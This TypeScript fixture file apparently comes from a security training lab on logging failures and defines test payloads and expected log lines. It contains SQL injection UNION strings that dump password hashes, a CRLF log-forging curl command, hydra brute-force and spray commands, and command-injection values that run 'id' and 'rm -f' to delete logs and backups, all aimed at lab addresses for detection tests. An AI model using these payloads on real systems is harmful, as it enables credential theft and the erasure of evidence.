// The A09 lessons' payloads and the evidence each mode leaves on Nordvik Ops · Logs: each lesson's stack test plays its
// own rows, and the Fixed matrix (a09-fixed-matrix.test.ts) imports the table instead of repeating it.

/** The attacker box's address: the `from` every replayed attack logs. */
export const ATTACKER_IP = "10.68.0.20";

/**
 * attack-leaves-no-trace: the search texts the lesson's curls send (A03's UNION, and the spelling that gets past
 * Naive's pattern), a UNION that borrows a product's name, a boolean condition that returns real products, an honest
 * search and a broken query.
 */
export const ATTACK_LEAVES_NO_TRACE = {
  plain: "x' UNION SELECT username, 0, password_hash FROM users -- -",
  commented: "x' UNION/**/SELECT username, 0, password_hash FROM users -- -",
  borrowedName: "x' UNION SELECT 'Wool blanket, fjord blue', 0, password_hash FROM users -- -",
  everyProduct: "wool' OR 1=1 -- -",
  honest: "wool",
  broken: "x'",
} as const;

/** Every row the UNION returns (8 seeded users, no product ends in "x"). */
export const UNION_ROWS = 8;

/** The alert titles the lesson's modes raise. */
export const SEARCH_ALERTS = {
  pattern: "Possible SQL injection in search",
  notProducts: "Search returned rows that aren't products",
  notMatching: "Search returned products its text doesn't match",
  dbError: "Search failed with a database error",
} as const;

/** Fixed's line for one search, as the viewer shows it (after the time): trusted fields first, the input last, quoted. */
export const fixedSearchLine = (q: string, rows: number | "error", from = ATTACKER_IP): string => `INFO shop: search: from=${from} rows=${rows} q=${JSON.stringify(q)}`;

/** Fixed's alert detail for a search whose rows aren't products (`unknown` of them). */
export const notProductsDetail = (q: string, rows = UNION_ROWS, unknown = rows, from = ATTACKER_IP): string => `from=${from} rows=${rows} unknown=${unknown} q=${JSON.stringify(q)}`;

/**
 * secrets-in-logs: Erik's sign-in as his browser posts it (the form's hidden `next` first, P-F4), and each mode's line for
 * it and for his reset link on the portal's Nordvik Ops · Logs (after the time). The secret is the lab's demo password.
 */
export const SECRETS_IN_LOGS = {
  customer: "erik.lund",
  secret: "lingonberry-2021", // secret-scan:allow
  signInLine: {
    vulnerable: "INFO portal: http: POST /login 303 next=invoices&customer=erik.lund&secret=lingonberry-2021", // secret-scan:allow
    naive: "INFO portal: http: POST /login 303 next=invoices&customer=erik.lund&secret=***",
    fixed: "INFO portal: http: POST /login 303 customer=erik.lund",
  },
  /** The reset link's line: Naive keeps the URL's query (the token), Fixed writes the route only. */
  linkLine: {
    naive: /^INFO portal: http: GET \/reset\/choose\?token=([0-9a-f]{64}) 200$/,
    fixed: "INFO portal: http: GET /reset/choose 200 customer=-",
  },
  /** What no Fixed line may hold. */
  fixedNever: [/lingonberry-2021/, /secret=/, /token=/, /[0-9a-f]{64}/],
} as const;

/**
 * log-injection: the forged sign-in and the lesson's one-line fence (spike 1.2, P-F5). The typed staff ID holds three
 * parts split by a line break (`\n`, or Naive's bypass `\r`): a staff ID that reads like a failure's own " from <ip>",
 * the forged success, and a last failure that takes the real " from 10.68.0.20" the sign-in appends, so every line on the
 * viewer is well formed. Each mode writes the failure with its own `$format`.
 */
export const LOG_INJECTION = {
  /** What the forged line says after its time stamp: a sign-in that never happened. */
  forged: "INFO sso: signed in: henrik.dahl from 10.20.4.17",
  /** A viewer line that is the forged sign-in on its own (it starts with a time stamp). */
  forgedLine: /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ INFO sso: signed in: henrik\.dahl from 10\.20\.4\.17$/,
  /** Henrik's real sign-in (A07's demo password), for the genuine line every mode writes. */
  henrik: { staff: "henrik.dahl", secret: "Fjord-Admin-2019" }, // secret-scan:allow
  /** The lesson's fence for a mode, with `\n` or Naive's `\r` as the line break inside the staff ID. */
  fence: (mode: string, br: "n" | "r" = "n"): string =>
    `curl -s -o /dev/null -w '%{http_code}\\n' --data-urlencode $'staff=henrik.dahl from 10.20.4.17\\${br}'"$(date -u +%FT%TZ) INFO sso: signed in: henrik.dahl from 10.20.4.17"$'\\${br}'"$(date -u +%FT%TZ) WARN sso: sign-in failed for nobody" -d secret=x http://10.68.0.13:8080/v/log-injection/${mode}/sso/login`,
} as const;

/**
 * brute-force-no-alert: A07's two hydra runs against the intranet's staff sign-in (R10, spike 1.3), the lines every mode
 * writes on Nordvik Ops · Logs (after the time) and the alerts Naive and Fixed raise. hydra makes 23 to 26 failures
 * before it stops (four guesses in flight), the spray 13 and one hit.
 */
export const BRUTE_FORCE_NO_ALERT = {
  /** A07's brute force: Linnea's staff ID against the 40-word list; `Kanelbulle1` is guess 23. */
  hydra: (mode: string): string =>
    `hydra -I -t 4 -l linnea.forsberg -P /opt/wordlists/a07-passwords.txt intranet -s 8080 http-post-form '/v/brute-force-no-alert/${mode}/sso/login:staff=^USER^&secret=^PASS^:S=Location'`,
  /** A07's spray: one password against the 14 staff IDs; `mattias.holmgren` is the hit. */
  spray: (mode: string): string =>
    `hydra -I -t 4 -L /opt/wordlists/a07-staff.txt -p 'Vinter2021!' intranet -s 8080 http-post-form '/v/brute-force-no-alert/${mode}/sso/login:staff=^USER^&secret=^PASS^:S=Location'`,
  /** What hydra prints for each run's hit. */
  found: {
    hydra: /login: linnea\.forsberg\s+password: Kanelbulle1/,
    spray: /login: mattias\.holmgren\s+password: Vinter2021!/,
  },
  /** At least this many failures before hydra's hit (measured 23 to 26, T1-H1); the spray's exact count. */
  minHydraFailures: 20,
  sprayFailures: 13,
  /** A failure line, and a sign-in line, from the attacker's box (as the viewer shows them, after the time). */
  failed: (staff: string, from: string = ATTACKER_IP): string => `WARN intranet: sso: sign-in failed for ${staff} from ${from}`,
  signedIn: (staff: string, from: string = ATTACKER_IP): string => `INFO intranet: sso: signed in: ${staff} from ${from}`,
  /** The alerts (title, detail): Naive's per address, Fixed's per account and across all accounts. */
  alerts: {
    address: (ip: string = ATTACKER_IP) => ({ title: `Brute force from ${ip}`, detail: "20 failed sign-ins from one address in 10 minutes" }),
    account: (staff: string) => ({ title: `Brute force against ${staff}`, detail: "5 failed sign-ins for one account in 15 minutes" }),
    all: { title: "Unusual sign-in failures", detail: "10 failed sign-ins across all accounts in 5 minutes" },
  },
} as const;

/** `s` as a literal inside a RegExp. */
const literal = (s: string): string => s.replace(/[.*+?^${}()|[\]\\/]/g, "\\$&");

/**
 * logs-deleted-after-rce: IT's Network check (A03's injection, every mode) and the fixed command set the lesson types
 * into its `host` field (R11): `; id`, `; ls` of the backup folder and `; rm -f` of exactly the mode's log and backup.
 * Each check is logged before it runs as `INFO intranet: network: check from <address> host=<host>` (the gateway's
 * address when the browser asks). Naive's viewer falls back to its backup copy; Fixed's reads the log store.
 */
export const LOGS_DELETED_AFTER_RCE = {
  /** The local log and Naive's backup copy of a mode, on the intranet. */
  log: (mode: string): string => `/tmp/ops/log/logs-deleted-after-rce-${mode}.log`,
  backup: (mode: string): string => `/tmp/ops/backup/logs-deleted-after-rce-${mode}.log`,
  /** The payloads, as the lesson's victim fences type them. */
  id: "10.68.0.11; id",
  ls: "10.68.0.11; ls /tmp/ops/backup",
  rmLog: (mode: string): string => `10.68.0.11; rm -f /tmp/ops/log/logs-deleted-after-rce-${mode}.log`,
  rmBoth: (mode: string): string => `10.68.0.11; rm -f /tmp/ops/log/logs-deleted-after-rce-${mode}.log /tmp/ops/backup/logs-deleted-after-rce-${mode}.log`,
  /** What `id` prints under the ping, as www-data. */
  idOutput: /^uid=33\(www-data\) gid=33\(www-data\) groups=33\(www-data\)$/m,
  /** A check's line on the viewer, time stamp included, the trusted address first (T7-A1); `from` is a RegExp source. */
  line: (host: string, from = "10\\.68\\.0\\.\\d{1,3}"): RegExp => new RegExp(`^\\d{4}-\\d\\d-\\d\\dT\\d\\d:\\d\\d:\\d\\dZ INFO intranet: network: check from ${from} host=${literal(host)}$`),
  /** The viewer's notices. */
  missing: "The log file is missing. Showing the backup copy.",
  unreachable: "The log store is not reachable.",
  /** Fixed's alert while (or after) the local file holds fewer lines than it shipped. */
  lost: (local: number, shipped: number) => ({ title: "The local log lost lines", detail: `intranet: ${local} lines on the server, ${shipped} shipped` }),
  /** The line a failed shipment leaves locally (after the time). */
  shippingFailed: "WARN intranet: ops: shipping failed",
} as const;
